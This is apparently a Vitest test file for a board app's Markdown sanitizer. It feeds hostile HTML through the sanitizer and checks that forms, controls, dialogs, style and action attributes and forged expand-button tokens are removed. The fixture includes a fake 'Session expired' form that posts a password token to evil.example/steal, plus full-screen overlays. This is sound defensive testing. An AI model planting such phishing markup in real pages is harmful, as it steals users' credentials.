// @vitest-environment jsdom
import { describe, expect, test } from 'vitest';
import { renderMarkdownSafe, sanitizeRenderedHtml } from './renderMarkdown';
import { SCROLL_TABLE_EXPAND_TOKEN_ATTR } from './markdownTables';

function parseHtml(html: string): DocumentFragment {
  const tpl = document.createElement('template');
  tpl.innerHTML = html;
  return tpl.content;
}

describe('board Markdown sanitizer hardening (V-23)', () => {
  const HOSTILE_CONTROLS = [
    '<form action="https://evil.example/steal" method="post">',
    '  <fieldset><legend>Session expired</legend>',
    '    <label>Token <input type="password" name="token" value="x"></label>',
    '    <input type="text" placeholder="username">',
    '    <input type="checkbox" checked>',
    '    <select><option>Admin</option></select>',
    '    <textarea>paste secret</textarea>',
    '    <button type="submit">Continue</button>',
    '    <output>1</output><meter value="0.5"></meter><progress value="50" max="100"></progress>',
    '  </fieldset>',
    '</form>',
    '<button type="button" data-scroll-table-expand="">Fake expand</button>',
    '<button type="button" class="scroll-table-expand" data-scroll-table-expand="">Expand table</button>',
    `<button type="button" class="scroll-table-expand" data-scroll-table-expand="" ${SCROLL_TABLE_EXPAND_TOKEN_ATTR}="forged-token">Expand table</button>`,
    '<dialog open style="position:fixed;inset:0;z-index:9999">Sign in again</dialog>',
    '<div style="position:fixed;inset:0;z-index:9999" action="https://evil.example">Overlay</div>',
    '<a href="https://example.test/docs" formaction="https://evil.example" action="https://evil.example" form="x" style="color:red">Docs</a>',
    '<div><button>First</button><button><span>Second</span></button><p>Safe paragraph</p></div>',
  ].join('\n');

  test('sanitizeRenderedHtml drops form, action/style attrs, form controls, dialog, and raw buttons', () => {
    const clean = sanitizeRenderedHtml(HOSTILE_CONTROLS);
    const root = parseHtml(clean);

    expect(root.querySelector('form, input, button, select, option, textarea, fieldset, legend, label, output, meter, progress, dialog')).toBeNull();
    for (const el of root.querySelectorAll('*')) {
      expect(el.hasAttribute('style')).toBe(false);
      expect(el.hasAttribute('action')).toBe(false);
      expect(el.hasAttribute('form')).toBe(false);
      expect(el.hasAttribute('formaction')).toBe(false);
      expect(el.hasAttribute(SCROLL_TABLE_EXPAND_TOKEN_ATTR)).toBe(false);
    }

    const link = root.querySelector('a');
    expect(link?.getAttribute('href')).toBe('https://example.test/docs');
    expect(root.textContent).toContain('Safe paragraph');
  });

  test('sanitizeRenderedHtml preserves safe classes, headings, lists, and data-file-link', () => {
    const html = sanitizeRenderedHtml(
      '<h2>Heading</h2><ul><li><a href="#" data-file-link="docs/spec.md" class="link">Spec</a></li></ul>',
    );
    const root = parseHtml(html);
    expect(root.querySelector('h2')?.textContent).toBe('Heading');
    const link = root.querySelector('a');
    expect(link?.getAttribute('data-file-link')).toBe('docs/spec.md');
    expect(link?.getAttribute('class')).toBe('link');
  });

  test('renderMarkdownSafe strips hostile UI controls while keeping real ScrollTable expand button', () => {
    const md = `${HOSTILE_CONTROLS}\n\n| Col A | Col B |\n|---|---|\n| 1 | 2 |\n`;
    const clean = renderMarkdownSafe(md);
    const root = parseHtml(clean);

    expect(root.querySelector('form, input, select, option, textarea, fieldset, legend, label, dialog')).toBeNull();
    const buttons = root.querySelectorAll('button');
    expect(buttons).toHaveLength(1);
    expect(buttons[0].textContent).toBe('Expand table');
    expect(buttons[0].getAttribute('class')).toBe('scroll-table-expand');
    expect(buttons[0].hasAttribute(SCROLL_TABLE_EXPAND_TOKEN_ATTR)).toBe(false);
    expect(clean).not.toContain('Fake expand');
    expect(clean).not.toContain('Continue');
    expect(clean).not.toContain(SCROLL_TABLE_EXPAND_TOKEN_ATTR);

    for (const el of root.querySelectorAll('*')) {
      expect(el.hasAttribute('style')).toBe(false);
      expect(el.hasAttribute('action')).toBe(false);
      expect(el.hasAttribute('formaction')).toBe(false);
    }
  });
});
